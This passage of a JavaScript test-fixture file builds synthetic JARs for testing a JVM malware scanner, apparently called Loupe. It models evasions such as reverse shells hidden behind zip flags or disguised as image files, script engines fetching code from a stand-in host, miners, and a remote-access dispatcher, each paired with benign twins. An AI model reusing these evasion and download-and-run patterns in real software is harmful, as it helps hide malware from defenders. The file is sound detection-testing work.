    ['javax/script/ScriptEngine', 'eval', `(${STR})Ljava/lang/Object;`, I]] })] }], MF('com.acme.s.Run')), expect: 'high', why: /script that runs programs/ };
E['script-engine-download'] = { build: () => jar([{ name: 'com/acme/s/Run', methods: [main({ strings: ['nashorn', 'http://203.0.113.7/stage.js'],
  calls: [C.url, C.open, ['javax/script/ScriptEngineManager', '<init>', '()V', SP], ['javax/script/ScriptEngineManager', 'getEngineByName', `(${STR})Ljavax/script/ScriptEngine;`, V],
    ['javax/script/ScriptEngine', 'eval', '(Ljava/io/Reader;)Ljava/lang/Object;', I]] })] }], MF('com.acme.s.Run')), expect: 'high', why: /script it downloads/ };
// A rules engine evaluating an expression its configuration holds.
E['twin-script-rules'] = { twinOf: 'script-engine-runtime', build: () => jar([{ name: 'org/example/rules/Eval', methods: [m('check', `(${STR})Z`, {
  strings: ['js', 'order.total > 100 && order.country == "NL"'], calls: [['javax/script/ScriptEngineManager', 'getEngineByName', `(${STR})Ljavax/script/ScriptEngine;`, V],
    ['javax/script/ScriptEngine', 'eval', `(${STR})Ljava/lang/Object;`, I]] })] }]), expect: 'low' };
// Groovy compiled dynamically calls through call sites named by string.
E['groovy-call-sites'] = { build: () => jar([{ name: 'com/acme/g/Script1', superName: 'groovy/lang/Script', methods: [
  m('run', '()Ljava/lang/Object;', { strings: ['http://203.0.113.7/a.sh', 'bash /tmp/a.sh'],
    calls: [['org/codehaus/groovy/runtime/callsite/CallSiteArray', '<init>', '(Ljava/lang/Class;[Ljava/lang/String;)V', SP], ['org/codehaus/groovy/runtime/callsite/CallSite', 'call', '(Ljava/lang/Object;)Ljava/lang/Object;', I]] }),
  m('$createCallSiteArray_1', '([Ljava/lang/String;)V', { access: 10, strings: ['toURL', 'getText', 'execute', 'write', 'getBytes'] }),
] }], MF('com.acme.g.Script1')), expect: 'high', why: /Groovy call site/ };

// ── The archive and the class files, as the JVM reads them ───────────────
E['zip-encrypted-flag'] = { build: () => jar([revShell], { manifest: { 'Main-Class': 'com.example.svc.Updater' }, zip: { flags: (n) => (n.endsWith('.class') ? 1 : 0) } }),
  expect: 'critical', why: /Reverse shell/ };
E['zip-encrypted-flag-decoy'] = { build: () => jar([revShell], { manifest: { 'Main-Class': 'com.example.svc.Updater' }, files: [['README.txt', 'hello']],
  zip: { flags: (n) => (n === 'README.txt' ? 1 : 0) } }), expect: 'critical', why: /Reverse shell/ };
E['class-under-directory-name'] = { build: () => jar([], { manifest: { 'Main-Class': 'com.example.svc.Updater' },
  files: [['com/example/svc/Updater.class/', classFile(revShell)]] }), expect: 'critical', why: /Reverse shell/ };
E['multi-release-override'] = { build: () => jar([{ name: 'com/example/svc/Updater', methods: [main({ strings: ['hello'] })] },
  ['META-INF/versions/11/com/example/svc/Updater.class', classFile(revShell)]], { manifest: { 'Main-Class': 'com.example.svc.Updater', 'Multi-Release': 'true' } }),
expect: 'critical', why: /Reverse shell/ };
E['class-under-other-path'] = { build: () => jar([['img/x.class', classFile(revShell)]], MF('com.example.svc.Updater')), expect: 'critical', why: /Reverse shell/ };
E['class-as-image-resource'] = { build: () => jar([{ name: 'com/acme/Boot', methods: [main({ strings: ['/assets/logo.png', 'com.example.svc.Updater'],
  calls: [C.res, C.readAll, ['com/acme/Boot$L', 'defineClass', `(${STR}[BII)Ljava/lang/Class;`, V], C.getMethod, C.invoke] })] },
{ name: 'com/acme/Boot$L', superName: 'java/lang/ClassLoader', methods: [] }],
{ manifest: { 'Main-Class': 'com.acme.Boot' }, files: [['assets/logo.png', classFile(revShell)]] }), expect: 'critical', why: /logo\.png/ };
E['jar-as-image-resource'] = { build: () => jar([{ name: 'com/acme/Boot', methods: [main({ strings: ['/assets/logo.png', 'lib.jar', 'com.example.svc.Updater', 'main'],
  calls: [C.res, C.temp, C.copy, C.toURI, C.toURL, C.urlLoader, C.loadClass, C.getMethod, C.invoke] })] }],
{ manifest: { 'Main-Class': 'com.acme.Boot' }, files: [['assets/logo.png', jar([revShell])]] }), expect: 'critical', why: /logo\.png/ };
E['class-renamed'] = { file: 'readme.txt', build: () => classFile(revShell), expect: 'critical', why: /Reverse shell/ };
E['class-old-version-trailing-bytes'] = { file: 'Updater.class', build: () => Buffer.concat([classFile(Object.assign({}, revShell, { major: 45 })), Buffer.alloc(5000, 0x41)]),
  expect: 'critical', why: /Reverse shell/ };
E['class-long-constants-and-switch'] = { build: () => jar([{ name: 'com/acme/W', pool: (h) => { h.long(1n << 40n); h.long(7); }, methods: [main({ strings: ['198.51.100.9'],
  code: (h) => [0xc4, 0x15, 0x01, 0x00, 0x57, 0x03, 0xaa, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, ...sbChars(h, '/bin/sh')],
  calls: [C.sock, C.sIn, C.sOut, C.pb, C.pbStart, C.pIn, C.pOut] })] }], MF('com.acme.W')), expect: 'critical', why: /Reverse shell/ };
// What Loupe cannot read is not cleared: a class entry whose header lies
// about its size inflates to 64 MiB of zeros (a bomb, not a class).
E['class-bomb'] = { build: () => {
  const b = jar([{ name: 'a/Ok', methods: [] }, ['a/Bomb.class', Buffer.alloc(64 * 1024 * 1024)]]);
  for (const at of [b.indexOf(Buffer.from('a/Bomb.class')) - 30 + 22, b.lastIndexOf(Buffer.from('a/Bomb.class')) - 46 + 24]) b.writeUInt32LE(200, at);
  return b;
}, expect: 'medium', why: /not analysed/ };

// ── Families the per-class rules did not cover ──────────────────────────
E['miner-stratum'] = { build: () => jar([{ name: 'com/acme/m/Miner', methods: [main({
  strings: ['stratum+tcp://pool.example-mine.invalid:3333', '--donate-level=1'], calls: [C.temp, C.fos, C.res, C.pb, C.pbStart] })] }], MF('com.acme.m.Miner')),
expect: 'high', why: /miner/ };
E['miner-xmrig-drop'] = { build: () => jar([{ name: 'com/acme/m/Miner', methods: [main({ strings: ['/xmrig', 'xmrig', '-o', 'pool.supportxmr.com:443', '--tls'],
  calls: [C.res, C.temp, C.copy, ['java/io/File', 'setExecutable', '(Z)Z', V], C.pb, C.pbStart] })] }],
{ manifest: { 'Main-Class': 'com.acme.m.Miner' }, files: [['xmrig', Buffer.from('\x7fELF inert')]] }), expect: 'high', why: /miner/ };
// A pool's statistics page in a wallet app: it reads the pool's API.
E['twin-pool-stats'] = { twinOf: 'miner-xmrig-drop', build: () => jar([{ name: 'org/example/wallet/PoolStats', methods: [m('refresh', '()V', {
  strings: ['https://supportxmr.com/api/miner/%s/stats', 'hashrate'], calls: [C.url, C.openConn, ['java/net/HttpURLConnection', 'getInputStream', '()Ljava/io/InputStream;', V]] })] }]),
expect: 'low' };
E['rat-dispatcher'] = { build: () => jar([{ name: 'com/acme/r/Client', methods: [main({
  strings: ['198.51.100.44', 'screenshot', 'keylog', 'download', 'upload', 'shell', 'exec', 'webcam', 'passwords'],
  calls: [C.sock, C.sIn, C.sOut, ['java/io/DataInputStream', 'readUTF', `()${STR}`, V], ['java/lang/String', 'equals', '(Ljava/lang/Object;)Z', V], C.rt, C.exec] })] }],
MF('com.acme.r.Client')), expect: 'high', why: /remote commands/ };
// A game server's admin console: commands over a socket, one runs a script.
E['twin-admin-console'] = { twinOf: 'rat-dispatcher', build: () => jar([{ name: 'org/example/server/Console', methods: [m('loop', '()V', {
  strings: ['kick', 'ban', 'restart', 'shutdown', 'info', 'ping', 'reload', 'say'],
  calls: [['java/net/ServerSocket', 'accept', '()Ljava/net/Socket;', V], C.sIn, C.sOut, ['java/io/DataInputStream', 'readUTF', `()${STR}`, V], C.pb, C.pbStart] })] }]), expect: 'low' };
E['rat-split-screen'] = { build: () => jar([
  { name: 'com/acme/r/Client', methods: [main({ strings: ['198.51.100.44'], calls: [C.sock, C.sIn, C.sOut, call('com/acme/r/Screen', 'grab', '()[B')] })] },
  { name: 'com/acme/r/Screen', methods: [m('grab', '()[B', { access: 9, calls: [['java/awt/Robot', '<init>', '()V', SP], ['java/awt/Robot', 'createScreenCapture', '(Ljava/awt/Rectangle;)Ljava/awt/image/BufferedImage;', V]] })] },
], MF('com.acme.r.Client')), expect: 'high', why: /screen capture.*across classes/ };

module.exports = { EVASIONS: E, classFile, jar, zip, manifest };
